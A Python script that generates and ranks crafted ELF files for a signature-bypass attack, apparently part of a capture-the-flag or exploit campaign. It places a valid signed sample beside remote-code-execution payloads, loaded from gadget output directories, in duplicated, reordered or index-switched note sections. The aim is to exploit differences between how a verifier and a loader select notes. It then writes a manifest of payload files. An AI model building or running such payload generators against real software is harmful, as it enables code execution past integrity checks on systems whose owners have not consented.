#!/usr/bin/env python3
"""Build a compact queue for ELF note-section parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-elf-note-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def align(data: bytes, boundary: int) -> bytes:
    return data + b"\x00" * ((boundary - len(data) % boundary) % boundary)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown ELF note value mode {value_mode}")


def note_type(name: str) -> int:
    mapping = {
        "Save": 1,
        "Digest": 2,
        "Payload": 3,
        "Sig": 4,
        "Data": 5,
        "Hash": 6,
        "Inner": 7,
        "Active": 8,
        "ActiveIndex": 9,
    }
    if name in mapping:
        return mapping[name]
    return 100 + sum(name.encode("ascii")) % 1000


def note_entry(name: str, value: bytes, value_mode: str, owner_mode: str) -> bytes:
    owner = b"CDX04" if owner_mode == "fixed_owner" else name.encode("ascii")
    desc = field_value(name, value, value_mode)
    body = struct.pack("<III", len(owner) + 1, len(desc), note_type(name))
    body += align(owner + b"\x00", 4)
    body += align(desc, 4)
    return body


def build_notes(groups: list[list[tuple[str, bytes]]], value_mode: str, owner_mode: str) -> bytes:
    return b"".join(note_entry(name, value, value_mode, owner_mode) for group in groups for name, value in group)


def shdr(name_off: int, sh_type: int, sh_flags: int, sh_addr: int, sh_offset: int, sh_size: int, sh_link: int = 0, sh_info: int = 0, sh_addralign: int = 1, sh_entsize: int = 0) -> bytes:
    return struct.pack("<IIQQQQIIQQ", name_off, sh_type, sh_flags, sh_addr, sh_offset, sh_size, sh_link, sh_info, sh_addralign, sh_entsize)


def phdr_note(note_offset: int, note_size: int) -> bytes:
    return struct.pack("<IIQQQQQQ", 4, 4, note_offset, 0, 0, note_size, note_size, 4)


def elf_header(phoff: int, shoff: int, phnum: int, shnum: int, shstrndx: int, e_type: int) -> bytes:
    ident = b"\x7fELF" + bytes([2, 1, 1, 0]) + b"\x00" * 8
    return ident + struct.pack("<HHIQQQIHHHHHH", e_type, 62, 1, 0, phoff, shoff, 0, 64, 56, phnum, 64, shnum, shstrndx)


def make_elf(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str, owner_mode: str) -> bytes:
    notes = build_notes(groups, value_mode, owner_mode)
    include_phdr = container_kind in {"elf64le_pt_note", "elf64le_exec_pt_note"}
    phoff = 64 if include_phdr else 0
    phnum = 1 if include_phdr else 0
    e_type = 2 if container_kind == "elf64le_exec_pt_note" else 1
    note_offset = 64 + (56 if include_phdr else 0)
    note_offset = (note_offset + 7) & ~7
    shstr = b"\x00.note.cdx\x00.shstrtab\x00"
    note_name = 1
    shstr_name = 11
    shstr_offset = note_offset + len(notes)
    shstr_offset = (shstr_offset + 7) & ~7
    shoff = shstr_offset + len(shstr)
    shoff = (shoff + 7) & ~7
    shnum = 3
    header = elf_header(phoff, shoff, phnum, shnum, 2, e_type)
    chunks = [header]
    if include_phdr:
        chunks.append(phdr_note(note_offset, len(notes)))
    current = sum(len(chunk) for chunk in chunks)
    chunks.append(b"\x00" * (note_offset - current))
    chunks.append(notes)
    current = sum(len(chunk) for chunk in chunks)
    chunks.append(b"\x00" * (shstr_offset - current))
    chunks.append(shstr)
    current = sum(len(chunk) for chunk in chunks)
    chunks.append(b"\x00" * (shoff - current))
    sh_table = [
        shdr(0, 0, 0, 0, 0, 0),
        shdr(note_name, 7, 0, 0, note_offset, len(notes), sh_addralign=4),
        shdr(shstr_name, 3, 0, 0, shstr_offset, len(shstr), sh_addralign=1),
    ]
    chunks.append(b"".join(sh_table))
    return b"".join(chunks)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"elf64le_pt_note", "elf64le_exec_pt_note"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        f"owner_mode:{rec.get('owner_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, owner_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, owner_mode, make_elf(container_kind, groups, value_mode, owner_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = ["elf64le_pt_note", "elf64le_sht_note", "elf64le_exec_pt_note"]
    value_modes = ["bare", "lines", "nullsep"]
    owner_modes = ["field_owner", "fixed_owner"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for owner_mode in owner_modes:
                for fieldset, payload_key, digest_key in fieldsets:
                    valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                    rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                    add_row(rows, "elf_valid_then_rce_notes", fieldset, container_kind, value_mode, owner_mode, [valid_fields, rce_fields])
                    add_row(rows, "elf_rce_then_valid_notes", fieldset, container_kind, value_mode, owner_mode, [rce_fields, valid_fields])
                    add_row(rows, "elf_duplicate_notes_valid_then_rce", fieldset, container_kind, value_mode, owner_mode, [[*valid_fields, *rce_fields]])
                    add_row(
                        rows,
                        "elf_active_next_split",
                        fieldset,
                        container_kind,
                        value_mode,
                        owner_mode,
                        [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest), ("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                    )
                    add_row(
                        rows,
                        "elf_index_one_split",
                        fieldset,
                        container_kind,
                        value_mode,
                        owner_mode,
                        [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest), (payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                    )
                add_row(rows, "elf_full_inner_valid_then_rce_notes", "inner", container_kind, value_mode, owner_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
                add_row(rows, "elf_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, owner_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
                add_row(rows, "elf_full_inner_active_next", "inner", container_kind, value_mode, owner_mode, [[("CurrentInner", valid_inner), ("NextInner", rce_inner), ("Active", b"next")]])
                add_row(rows, "elf_full_inner_index_one", "inner", container_kind, value_mode, owner_mode, [[("Inner0", valid_inner), ("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, owner_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_elf_note_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{owner_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_elf_note",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "owner_mode": owner_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in ELF note descriptors to target SHT_NOTE/PT_NOTE parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_elf_note_rank"] = idx
        rec["inner_elf_note_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "owner_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("owner_modes", str(rec.get("owner_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
